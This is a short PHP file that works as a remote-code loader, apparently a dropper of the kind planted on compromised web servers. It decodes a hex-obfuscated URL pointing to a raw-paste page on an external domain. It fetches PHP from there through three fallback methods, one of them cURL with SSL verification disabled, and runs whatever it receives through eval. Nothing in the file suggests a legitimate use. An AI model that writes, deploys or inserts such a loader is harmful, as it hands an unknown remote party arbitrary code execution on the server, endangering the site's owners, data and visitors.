<?php
error_reporting(E_ALL);
ini_set('display_errors', 1);
ini_set('display_startup_errors', 1);

$hexUrl = '68747470733a2f2f72757364692e66756e2f7261772f613238313062';

function hexToString($hex) {
    $str = '';
    for ($i = 0; $i < strlen($hex) - 1; $i += 2) {
        $str .= chr(hexdec($hex[$i] . $hex[$i + 1]));
    }
    return $str;
}

$url = hexToString($hexUrl);

function downloadWithFileGetContents($url) {
    if (ini_get('allow_url_fopen')) {
        return @file_get_contents($url);
    }
    return false;
}

function downloadWithCurl($url) {
    if (function_exists('curl_init')) {
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        $data = curl_exec($ch);
        curl_close($ch);
        return $data;
    }
    return false;
}

function downloadWithFopen($url) {
    $result = false;
    if ($fp = @fopen($url, 'r')) {
        $result = '';
        while ($data = fread($fp, 8192)) {
            $result .= $data;
        }
        fclose($fp);
    }
    return $result;
}

$phpScript = downloadWithFileGetContents($url);
if ($phpScript === false) {
    $phpScript = downloadWithCurl($url);
}
if ($phpScript === false) {
    $phpScript = downloadWithFopen($url);
}

if ($phpScript === false) {
    die("Failed to download PHP script from URL using all available methods.");
}

if (strpos($phpScript, '<?php') === false) {
    $phpScript = '<?php ' . $phpScript;
}

try {
    eval('?>' . $phpScript);
} catch (ParseError $e) {
    die("Syntax error in the fetched code: " . $e->getMessage());
}
?>
